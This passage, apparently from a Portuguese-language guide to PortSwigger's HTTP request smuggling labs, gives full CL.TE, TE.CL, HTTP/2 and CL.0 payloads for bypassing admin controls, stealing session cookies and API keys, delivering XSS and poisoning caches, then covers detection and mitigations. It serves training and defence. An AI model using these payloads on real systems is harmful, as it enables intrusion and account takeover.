# Requisição 2 (normal) - nova conexão
curl -s -o /dev/null -w "%{http_code}" \
  --http1.1 \
  "https://SEU-LAB-ID.web-security-academy.net/"
```

---

### Lab 5: HTTP request smuggling, confirming a TE.CL vulnerability via differential responses
**Nível:** Practitioner  
**Objetivo:** Confirmar TE.CL obtendo 404 em requisição normal.

#### Configuração
- Desmarque "Update Content-Length" no Repeater

#### Requisição 1 — Ataque (nova conexão)

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

5e
POST /404 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1
0

```

> `5e` hex = 94 bytes. Conte os bytes de `POST /404 HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\nx=1\r\n`.

#### Requisição 2 — Normal (nova conexão)

```http
GET / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
```

#### Resultado esperado
Requisição 2 retorna **404** → vulnerabilidade TE.CL confirmada.

---

### Lab 6: Exploiting HTTP request smuggling to bypass front-end security controls, CL.TE vulnerability
**Nível:** Practitioner  
**Objetivo:** Acessar `/admin` (bloqueado pelo front-end) e deletar o usuário carlos.

#### Passo 1: Verificar bloqueio

```http
GET /admin HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
```
Resposta: `401 Unauthorized` — acesso bloqueado pelo front-end.

#### Passo 2: Tentar bypass simples (enviar DUAS vezes)

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 37
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-Ignore: X
```

Resposta: ainda bloqueado — precisa do header `Host: localhost`.

#### Passo 3: Adicionar Host: localhost (enviar DUAS vezes)

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 116
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

Segunda resposta: painel admin visível (200 OK com links de admin).

#### Passo 4: Deletar carlos (enviar DUAS vezes)

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 139
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

#### Resultado esperado
Lab resolvido: carlos deletado.

---

### Lab 7: Exploiting HTTP request smuggling to bypass front-end security controls, TE.CL vulnerability
**Nível:** Practitioner  
**Objetivo:** Acessar `/admin` e deletar carlos via TE.CL.

#### Configuração
- Desmarque "Update Content-Length" no Repeater

#### Passo 1: Acesso ao admin com Host: localhost (enviar DUAS vezes)

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

71
POST /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1

0

```

> `71` hex = 113 bytes. Recalcule para seu payload exato contando todos os bytes do bloco smugglado.

#### Passo 2: Deletar carlos (enviar DUAS vezes)

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

87
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1

0

```

> `87` hex = 135 bytes.

---

### Lab 8: Exploiting HTTP request smuggling to reveal front-end request rewriting
**Nível:** Practitioner  
**Objetivo:** Descobrir o header de IP customizado adicionado pelo front-end e usá-lo para acessar `/admin`.

#### Passo 1: Revelar o header customizado

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 124
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 200
Connection: close

search=test
```

Envie duas vezes. A segunda resposta conterá:
```
<h1>2 search results for 'testPOST / HTTP/1.1
X-WhateverHeader-Ip: 1.2.3.4
Host: SEU-LAB-ID.web-security-academy.net
...'</h1>
```

Anote o nome do header customizado (ex: `X-AbCdEf-Ip`).

#### Passo 2: Acessar /admin com o header descoberto

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 143
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-AbCdEf-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10
Connection: close

x=1
```

*(Substitua `X-AbCdEf-Ip` pelo header real descoberto no passo 1)*

#### Passo 3: Deletar carlos

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 166
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
X-AbCdEf-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10
Connection: close

x=1
```

---

### Lab 9: Exploiting HTTP request smuggling to capture other users' requests
**Nível:** Practitioner  
**Objetivo:** Capturar a requisição de outro usuário (incluindo cookie de sessão) via campo de comentário.

#### Passo 1: Explorar o formulário de comentários

Faça um comentário normal e intercepte o POST:
```http
POST /post/comment HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SUA-SESSAO
Content-Type: application/x-www-form-urlencoded

csrf=SEU-CSRF&postId=5&name=Test&email=test@test.com&website=&comment=test
```

#### Passo 2: Construir o payload de captura

Reordene para que `comment=` seja o **último** parâmetro. O `Content-Length: 400` no corpo smugglado é maior que o real — o back-end aguardará os bytes extras:

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 256
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 400
Cookie: session=SUA-SESSAO

csrf=SEU-CSRF-TOKEN&postId=5&name=Atacante&email=atacante@evil.com&website=&comment=
```

#### Passo 3: Aguardar e recuperar

1. Envie o payload várias vezes (a cada 30s)
2. Navegue até `/post?postId=5`
3. O comentário conterá a requisição da vítima:
   ```
   GET / HTTP/1.1
   Host: SEU-LAB-ID.web-security-academy.net
   Cookie: session=COOKIE-DA-VITIMA
   ...
   ```
4. Copie o cookie de sessão da vítima
5. Substitua seu cookie pelo da vítima no navegador

#### Ajuste fino
Se o cookie aparecer truncado, aumente o `Content-Length` gradualmente (500, 600, 700...).

---

### Lab 10: Exploiting HTTP request smuggling to deliver reflected XSS
**Nível:** Practitioner  
**Objetivo:** Fazer a vítima receber um alert(1) via XSS em User-Agent smugglado.

#### Contexto
A aplicação reflete o `User-Agent` em um campo hidden do formulário de comentários em posts do blog.

#### Payload (CL.TE)

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 150
Transfer-Encoding: chunked

0

GET /post?postId=5 HTTP/1.1
User-Agent: a"/><script>alert(1)</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
```

#### Procedimento
1. Identifique um postId válido (ex: `postId=5`)
2. Envie o payload repetidamente
3. A cada poucos POSTs, a vítima simulada faz uma requisição
4. A vítima recebe `/post?postId=5` com seu User-Agent injetado no HTML
5. O script executa no contexto do site

#### Como o XSS é entregue

O HTML gerado pelo servidor inclui:
```html
<input type="hidden" name="userAgent" value="a"/><script>alert(1)</script>">
```

---

### Lab 11: Response queue poisoning via H2.TE request smuggling
**Nível:** Expert  
**Objetivo:** Usar response queue poisoning para roubar sessão do admin e deletar carlos.

#### Configuração
- Protocolo: **HTTP/2** no Inspector do Burp
- O header `transfer-encoding: chunked` deve ser adicionado manualmente

#### Passo 1: Confirmar smuggling H2.TE

```
POST / HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Transfer-Encoding: chunked

0

SMUGGLED
```

Se uma em cada duas respostas for 404 → H2.TE confirmado.

#### Passo 2: Payload de response queue poisoning

Smuggle uma requisição **completa** para uma rota inexistente (facilita identificar respostas capturadas):

```
POST /x HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Transfer-Encoding: chunked

0

GET /x HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net

```

*(O `\r\n\r\n` após o Host é obrigatório — completa a requisição smugglada)*

#### Passo 3: Capturar resposta do admin

1. Envie o payload → receba 404 (sua resposta)
2. Aguarde ~5 segundos
3. Envie qualquer requisição GET → pode receber resposta de outro usuário
4. Repita até capturar um `302 Found` com `Set-Cookie: session=ADMIN-SESSION`

#### Passo 4: Usar sessão roubada

```http
GET /admin HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=ADMIN-SESSION-ROUBADA
```

#### Passo 5: Deletar carlos

```http
GET /admin/delete?username=carlos HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=ADMIN-SESSION-ROUBADA
```

#### Dica: Resetar conexão envenenada

Se continuar recebendo respostas de outros usuários sem conseguir o admin, envie 10 requisições normais GET para "drenar" a fila e recomeçar.

---

### Lab 12: H2.CL request smuggling
**Nível:** Expert  
**Objetivo:** Explorar H2.CL para fazer a vítima carregar JavaScript malicioso do exploit server.

#### Configuração
- Protocolo: **HTTP/2**
- Inspector: adicione header `content-length: 0`

#### Passo 1: Confirmar H2.CL

```
POST / HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Content-Length: 0

SMUGGLED
```

Se uma em cada duas respostas for 404 → H2.CL confirmado.

#### Passo 2: Configurar exploit server

No exploit server da PortSwigger:
- Path: `/resources`
- Response body:
  ```javascript
  alert(document.cookie)
  ```

#### Passo 3: Payload de smuggling

```
POST / HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Content-Length: 0

GET /resources HTTP/1.1
Host: SEU-EXPLOIT-SERVER.exploit-server.net
Content-Length: 5

x=1
```

#### Passo 4: Enviar repetidamente

Envie o payload a cada ~10 segundos. A vítima simulada periodicamente importa `/resources/js/tracking.js`. Quando sua requisição smugglada estiver no buffer no momento certo, a vítima recebe redirect para seu exploit server.

---

### Lab 13: HTTP/2 request smuggling via CRLF injection
**Nível:** Expert  
**Objetivo:** Usar CRLF injection em header HTTP/2 para smugglar requisição e capturar cookie da vítima.

#### Configuração
- Protocolo: **HTTP/2** no Inspector

#### Passo 1: Injetar Transfer-Encoding via CRLF

No Inspector do Burp, adicione header:
- Nome: `foo`
- Valor: *(pressione Shift+Enter para newline real)*
  ```
  bar
  Transfer-Encoding: chunked
  ```

#### Passo 2: Payload de captura de sessão

Corpo da requisição:
```
0

POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SUA-SESSAO
Content-Length: 800

search=test
```

*(O Content-Length: 800 é inflado para absorver a próxima requisição da vítima)*

#### Passo 3: Execução

1. Envie a requisição
2. Atualize a página principal imediatamente
3. Aguarde até 15 segundos se necessário
4. Verifique o histórico de buscas em `/my-account` ou na resposta
5. O cookie da vítima estará nos resultados de busca refletidos

#### Por que funciona

O downgrade HTTP/2 → HTTP/1.1 converte seu header `foo: bar\r\nTransfer-Encoding: chunked` em dois headers separados:
```http
foo: bar
Transfer-Encoding: chunked
```

O back-end processa como chunked. O chunk `0` termina a requisição, e o restante do corpo (o POST smugglado) fica no socket.

---

### Lab 14: HTTP/2 TE request smuggling via CRLF injection (Request Splitting)
**Nível:** Expert  
**Objetivo:** Usar CRLF injection para splitting de requisição e response queue poisoning.

#### Configuração
- Protocolo: **HTTP/2**
- Mude o path para `/x` (endpoint inexistente — facilita identificar respostas capturadas)

#### Passo 1: Injetar requisição completa via CRLF

No Inspector, adicione header:
- Nome: `foo`
- Valor (com Shift+Enter para newlines reais):
  ```
  bar
  
  GET /x HTTP/1.1
  Host: SEU-LAB-ID.web-security-academy.net
  ```

*(A linha em branco é obrigatória para completar os headers da requisição injetada)*

#### Passo 2: Enviar e capturar resposta do admin

1. Envie a requisição → receba 404 (normal)
2. Aguarde ~5 segundos
3. Reenvie → captura resposta de outro usuário
4. Repita até obter `302` com `Set-Cookie` do admin

#### Passo 3: Acessar admin e deletar carlos

```http
GET /admin HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=COOKIE-DO-ADMIN
```

Depois:
```http
GET /admin/delete?username=carlos HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=COOKIE-DO-ADMIN
```

#### Diferença entre Lab 13 e 14

| Lab 13 | Lab 14 |
|--------|--------|
| Smuggla prefixo de requisição | Smuggla requisição completa |
| Captura cookie da vítima via reflexão | Response queue poisoning |
| CL.TE via CRLF | Request splitting via CRLF |

---

### Lab 15: CL.0 request smuggling
**Nível:** Practitioner  
**Objetivo:** Identificar endpoint vulnerável a CL.0 e usá-lo para acessar `/admin` e deletar carlos.

#### Passo 1: Identificar endpoint vulnerável

No Burp Repeater, crie dois tabs e agrupe-os.

**Tab 1 (ataque):**
```http
POST /resources/images/blog.svg HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SUA-SESSAO
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 34

GET /hopefully404 HTTP/1.1
Foo: x
```

**Tab 2 (normal):**
```http
GET / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SUA-SESSAO
```

**Configuração:** Selecione "Send group in sequence (single connection)"

**Resultado:** Se Tab 2 retornar 404 → `/resources/images/blog.svg` é vulnerável a CL.0

#### Por que este endpoint é vulnerável

Endpoints de arquivos estáticos como imagens SVG geralmente não processam corpo. O servidor ignora o Content-Length, tratando o corpo como se fosse Content-Length: 0. O corpo (nossa requisição smugglada) fica no socket.

#### Passo 2: Acessar painel admin

**Tab 1:**
```http
POST /resources/images/blog.svg HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SUA-SESSAO
Connection: keep-alive
Content-Length: 34

GET /admin HTTP/1.1
Foo: x
```

**Tab 2:** mesma requisição GET normal

Segunda resposta = conteúdo do `/admin`

#### Passo 3: Deletar carlos

**Tab 1:**
```http
POST /resources/images/blog.svg HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SUA-SESSAO
Connection: keep-alive
Content-Length: 52

GET /admin/delete?username=carlos HTTP/1.1
Foo: x
```

Envie o grupo em sequência na mesma conexão.

---

### Lab 16: Exploiting HTTP request smuggling to perform web cache poisoning
**Nível:** Expert  
**Objetivo:** Envenenar o cache para que vítimas que carregam `/resources/js/tracking.js` recebam JavaScript malicioso.

#### Passo 1: Configurar exploit server

No exploit server da PortSwigger:
- Path: `/post/next` (ou qualquer path que a aplicação usa)
- Body:
  ```javascript
  alert(document.cookie)
  ```

#### Passo 2: Teste inicial — confirmar redirect manipulável

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 129
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: qualquer-host.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

Verifique se a segunda resposta inclui redirect para `qualquer-host.com`.

#### Passo 3: Payload de envenenamento do cache

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 193
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: SEU-EXPLOIT-SERVER.exploit-server.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

#### Passo 4: Verificar envenenamento

```http
GET /resources/js/tracking.js HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
```

Se retornar `302` para seu exploit server → cache envenenado.

#### Passo 5: Aguardar vítima

A vítima simulada carrega a página periodicamente. Com o cache envenenado, ela receberá seu JavaScript malicioso automaticamente.

#### Cadeia de eventos

```
Atacante smuggla GET /post/next com Host: exploit-server
  → Back-end processa e retorna 302 → exploit-server/post
  → Front-end associa esse 302 ao próximo recurso na fila: /resources/js/tracking.js
  → Cache armazena: GET /resources/js/tracking.js → 302 → exploit-server
  → Vítima carrega a página → tracking.js → redirect → alert(document.cookie)
```

---

### Lab 17: Exploiting HTTP request smuggling to perform web cache deception
**Nível:** Expert  
**Objetivo:** Fazer o cache armazenar dados sensíveis (API key) da vítima em URL pública.

#### Passo 1: Verificar que /my-account não é cacheado

```http
GET /my-account HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SUA-SESSAO
```

Verifique ausência de headers de cache (`Cache-Control: no-store`, etc.).

#### Passo 2: Payload de smuggling

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 42
Transfer-Encoding: chunked

0

GET /my-account HTTP/1.1
X-Ignore: X
```

Envie várias vezes (3-5 tentativas).

#### Passo 3: Verificar se API key foi cacheada

Abra janela anônima (sem autenticação):

```http
GET /resources/js/tracking.js HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
```

*(Ou use Burp Search para encontrar "Your API Key" em respostas recentes)*

#### Passo 4: Extrair API key

Se o cache armazenou a resposta de `/my-account` contra uma URL estática, o conteúdo incluirá:
```html
<div>Your API Key is: API-KEY-DA-VITIMA</div>
```

#### Mecanismo

```
Smuggle: GET /my-account HTTP/1.1\r\nX-Ignore: X
Vítima faz: GET / HTTP/1.1\r\nCookie: session=...
Back-end monta: GET /my-account HTTP/1.1\r\nX-Ignore: XGET / HTTP/1.1\r\nCookie: session=VITIMA
  → Processa /my-account com cookie da vítima
  → Retorna página com API key da vítima
Front-end: associa resposta à URL que pensou estar processando (ex: /resources/js/tracking.js)
Cache armazena: GET /resources/js/tracking.js → página com API key
```

---

## 23. Ferramentas e Mitigações

### Ferramentas para teste

#### Burp Suite — Configurações essenciais

```
Repeater → Uncheck "Update Content-Length"  (para TE.CL)
Inspector → Request attributes → Protocol: HTTP/1 ou HTTP/2
Repeater → New group → Send group in sequence (single connection)  (para CL.0)
```

#### HTTP Request Smuggler (extensão Burp)

Instale via Extender → BApp Store → "HTTP Request Smuggler"

Uso:
1. Selecione uma requisição no Proxy History
2. Clique direito → Extensions → HTTP Request Smuggler → Smuggle Probe
3. A extensão testa automaticamente CL.TE, TE.CL e variações de ofuscação

#### curl — teste manual

```bash
# CL.TE básico
curl -v --http1.1 \
  -H "Content-Length: 6" \
  -H "Transfer-Encoding: chunked" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-binary $'0\r\n\r\nG' \
  "https://alvo.com/"

# TE.CL - desabilitar cálculo automático de CL
# Use Burp Suite pois curl recalcula Content-Length automaticamente
```

#### Python — script de detecção por timing

```python
import socket
import time

def test_clte_timing(host, port=443):
    """Detecta CL.TE via timing attack"""
    payload = (
        "POST / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: 4\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
        "1\r\n"
        "A\r\n"
        "X"  # Intencionalmente incompleto
    )
    
    start = time.time()
    # Implementar conexão SSL e envio
    # Medir tempo até resposta
    elapsed = time.time() - start
    
    if elapsed > 5:
        print(f"[!] Possível CL.TE detectado! Tempo: {elapsed:.1f}s")
    else:
        print(f"[-] Sem indicação de CL.TE. Tempo: {elapsed:.1f}s")
```

### Mitigações

#### Para desenvolvedores e equipes de segurança

**1. Use HTTP/2 end-to-end**
```nginx
# Nginx — forçar HTTP/2 para backend
upstream backend {
    server backend:8080;
    keepalive 32;
}
server {
    listen 443 ssl http2;
    location / {
        # Se possível, use gRPC ou HTTP/2 diretamente
        proxy_pass http://backend;
    }
}
```

**2. Desabilitar reutilização de conexão (mitiga parcialmente)**
```nginx
proxy_http_version 1.1;
proxy_set_header Connection "";  # Força nova conexão por request
```

**3. Normalizar headers ambíguos**
```
# Rejeitar requisições com ambos CL e TE
# Ou sempre priorizar TE sobre CL consistentemente
```

**4. Validar e sanitizar headers em downgrade HTTP/2→HTTP/1**
```
# No front-end que faz downgrade:
# - Remover Transfer-Encoding: chunked de requisições HTTP/2
# - Validar que Content-Length injetado bate com tamanho real do frame
# - Sanitizar \r\n em valores de headers
```

**5. Configurações específicas**

HAProxy:
```
option http-server-close      # Fecha conexão após cada resposta
timeout tunnel 0              # Desabilita tunnel keepalive
```

Apache:
```apache
# mod_proxy — desabilitar keepalive para backend
ProxyStatus On
SetEnv proxy-nokeepalive 1
```

**6. WAF — regras para detectar smuggling**
```
# Bloquear requisições com ambos headers
if (request.http.Content-Length && request.http.Transfer-Encoding) {
    return(synth(400, "Ambiguous request"));
}
```

### Checklist de teste de HTTP Request Smuggling

```
[ ] Testar CL.TE via timing (espera >10s)
[ ] Testar TE.CL via timing
[ ] Confirmar com differential responses (conexões separadas)
[ ] Testar variações de TE obfuscado
[ ] Testar HTTP/2 com content-length injetado (H2.CL)
[ ] Testar HTTP/2 com transfer-encoding injetado (H2.TE)
[ ] Testar CRLF injection em headers HTTP/2
[ ] Testar endpoints de recursos estáticos para CL.0
[ ] Testar response queue poisoning se H2.TE confirmado
[ ] Verificar caching para amplificação de impacto
[ ] Buscar endpoints que refletem parâmetros (para revelar headers)
[ ] Buscar endpoints que armazenam dados (para capturar requisições)
[ ] Testar XSS em headers refletidos (User-Agent, Referer, etc.)
```

---

## Referências

- [PortSwigger: What is HTTP Request Smuggling?](https://portswigger.net/web-security/request-smuggling)
- [PortSwigger: Finding HTTP Request Smuggling](https://portswigger.net/web-security/request-smuggling/finding)
- [PortSwigger: Exploiting HTTP Request Smuggling](https://portswigger.net/web-security/request-smuggling/exploiting)
- [PortSwigger: Advanced Request Smuggling (HTTP/2)](https://portswigger.net/web-security/request-smuggling/advanced)
- [PortSwigger: Browser-Powered Request Smuggling](https://portswigger.net/web-security/request-smuggling/browser)
- [PortSwigger: CL.0 Request Smuggling](https://portswigger.net/web-security/request-smuggling/browser/cl-0)
- [PortSwigger: Response Queue Poisoning](https://portswigger.net/web-security/request-smuggling/advanced/response-queue-poisoning)
- [HTTP Request Smuggler Extension (GitHub)](https://github.com/PortSwigger/http-request-smuggler)
- [RFC 7230: Message Syntax and Routing](https://tools.ietf.org/html/rfc7230)
- [PortSwigger Research: Browser-Powered Desync Attacks](https://portswigger.net/research/browser-powered-desync-attacks)
